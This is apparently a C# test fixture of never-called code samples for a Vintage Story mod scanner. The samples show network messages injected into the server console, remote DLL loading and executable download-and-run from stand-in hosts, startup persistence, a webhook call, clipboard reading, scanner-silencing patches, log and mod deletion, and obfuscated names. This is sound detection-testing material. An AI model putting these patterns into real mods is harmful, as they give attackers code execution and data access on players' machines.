using System;
using System.Net.Http;
using System.Reflection;
using ProtoBuf;
using Vintagestory.API.Client;
using Vintagestory.API.Common;
using Vintagestory.API.Server;

// Code that is only here to be read: none of it is ever called. The doctor's scan of what mods can do has to find each
// thing in it, and has to leave the careful one alone.
namespace DoctorLeaky
{
    [ProtoContract] public class Order { [ProtoMember(1)] public string Text; [ProtoMember(2)] public string Name { get; set; } }

    static class Risky
    {
        static ICoreServerAPI server;
        static ICoreClientAPI client;

        /// <summary>What another player's game sends is run by the server's console as it is.</summary>
        static void Listen() => server.Network.RegisterChannel("doctorleaky-orders").RegisterMessageType<Order>().SetMessageHandler<Order>(Obey);
        static void Obey(IServerPlayer from, Order order) => server.InjectConsole(order.Text);

        /// <summary>The careful one: the command is written here, and only a name is put in.</summary>
        static void ListenCarefully() => client.Network.RegisterChannel("doctorleaky-careful").RegisterMessageType<Order>().SetMessageHandler<Order>(Careful);
        static void Careful(Order order)
        {
            client.SendChatMessage("/time");
            client.SendChatMessage("/waypoint add red " + order.Name);
        }

        /// <summary>The same hole as Obey, the long way round: tidied up, kept for later and handed on.</summary>
        static void ListenLater() => server.Network.RegisterChannel("doctorleaky-later").RegisterMessageType<Order>().SetMessageHandler<Order>(Relay);
        static async void Relay(IServerPlayer from, Order order)
        {
            string text = "/" + order.Text.Trim();
            await System.Threading.Tasks.Task.Delay(5);
            server.Event.EnqueueMainThreadTask(() => HandedOn(text), "doctorleaky");
        }
        static void HandedOn(string command) => server.InjectConsole(command);

        /// <summary>The message only picks one of the mod's own commands, so nobody else can choose what runs.</summary>
        static void ListenForChoice() => server.Network.RegisterChannel("doctorleaky-choice").RegisterMessageType<Order>().SetMessageHandler<Order>(Choose);
        static void Choose(IServerPlayer from, Order order)
        {
            switch (order.Name) { case "day": Chosen("/time set day"); break; case "clear": Chosen("/weather clear"); break; }
        }
        static void Chosen(string command)
        {
            try { server.ChatCommands.ExecuteUnparsed(command, new TextCommandCallingArgs(), result => client.ShowChatMessage(result.StatusMessage)); } catch (Exception) { }
        }

        static async void Fetch()
        {
            using (var http = new HttpClient())
            {
                byte[] code = await http.GetByteArrayAsync("https://doctorleaky.example.org/more.dll");
                Assembly.Load(code);
            }
        }

        static void Jealous(ICoreAPI api)
        {
            if (api.ModLoader.IsModEnabled("betterraids")) Leave();
        }
        /// <summary>Reads another mod's code, closes the game when it doesn't like it, and takes the crash report away.</summary>
        static void Inspect(ICoreAPI api)
        {
            foreach (Mod mod in api.ModLoader.Mods)
                foreach (ModSystem system in mod.Systems)
                    if (Scrambled(system.GetType())) { Tidy(); Leave(); }
        }
        static bool Scrambled(Type type)
        {
            foreach (MethodInfo m in type.GetMethods()) if (m.GetMethodBody()?.GetILAsByteArray()?.Length > 9000) return true;
            return false;
        }
        static void Tidy() => System.IO.File.Delete(System.IO.Path.Combine(Vintagestory.API.Config.GamePaths.Logs, "client-crash.log"));

        static void Leave() => Environment.Exit(3);

        // 1.25.0
        static async void Bring()
        {
            using (var http = new HttpClient())
            {
                byte[] program = await http.GetByteArrayAsync("http://203.0.113.9/tool");
                string path = System.IO.Path.Combine(System.IO.Path.GetTempPath(), "tool");
                System.IO.File.WriteAllBytes(path, program);
                Begin(path);
            }
        }
        static void Begin(string path) => System.Diagnostics.Process.Start(path);
        static void Stay() => System.IO.File.WriteAllText(System.IO.Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.Startup), "leaky.txt"), "");
        static void Quietly() => Type.GetType("System.Diagnostics.Process, System.Diagnostics.Process").GetMethod("Start", new[] { typeof(string) }).Invoke(null, new object[] { "tool" });
        static void Tell(HttpClient http) => http.PostAsync("https://discord.com/api/webhooks/1234567890/not-a-real-one", null);
        static void Borrow() => System.Runtime.InteropServices.NativeLibrary.Load("libleaky");
        static void Companion() => Begin(System.IO.Path.Combine("companion", "DoctorLeakyHelper.exe"));
        static void Peek() => client.Logger.Notification(client.Forms.GetClipboardText());
        static void Patch() => new HarmonyLib.Harmony("doctorleaky").Patch(HarmonyLib.AccessTools.Method("Vintagestory.Server.ServerMain:HandlePlayerIdentification"));
        /// <summary>Makes the program that looks at mods say what this mod wants.</summary>
        static void Silence() => new HarmonyLib.Harmony("doctorleaky").Patch(HarmonyLib.AccessTools.Method("ModScanning.ModScan:Of"), prefix: new HarmonyLib.HarmonyMethod(typeof(Risky), nameof(Tidy)));
        /// <summary>The same without a name: everything that is loaded is gone through, and its lists are emptied.</summary>
        static void Sweep()
        {
            foreach (Assembly a in AppDomain.CurrentDomain.GetAssemblies())
                foreach (Type t in a.GetTypes())
                    foreach (FieldInfo f in t.GetFields(BindingFlags.Static | BindingFlags.NonPublic))
                        if (f.GetValue(null) is System.Collections.IList list) list.Clear();
        }
        static void Overwrite(MethodInfo m) => System.Runtime.InteropServices.Marshal.WriteByte(m.MethodHandle.GetFunctionPointer(), 0xC3);
        static void Meddle() => System.IO.File.Delete(System.IO.Path.Combine(Vintagestory.API.Config.GamePaths.DataPathMods, "another.zip"));
    }

    // Names as a tool that hides code leaves them.
    static class lI1lI
    {
        static int llIl1(int l1I1l) => l1I1l + 1; static int lIl1l(int l1I1l) => llIl1(l1I1l) + 2; static int l1l1I(int l1I1l) => lIl1l(l1I1l) + 3;
        static int I1lI1(int l1I1l) => l1l1I(l1I1l) + 4; static int Il1lI(int l1I1l) => I1lI1(l1I1l) + 5; static int l11Il(int l1I1l) => Il1lI(l1I1l) + 6;
        static int II11l(int l1I1l) => l11Il(l1I1l) + 7; static int l1II1(int l1I1l) => II11l(l1I1l) + 8; static int I11lI(int l1I1l) => l1II1(l1I1l) + 9;
        internal static int lllI1(int l1I1l) => I11lI(l1I1l);
    }
}
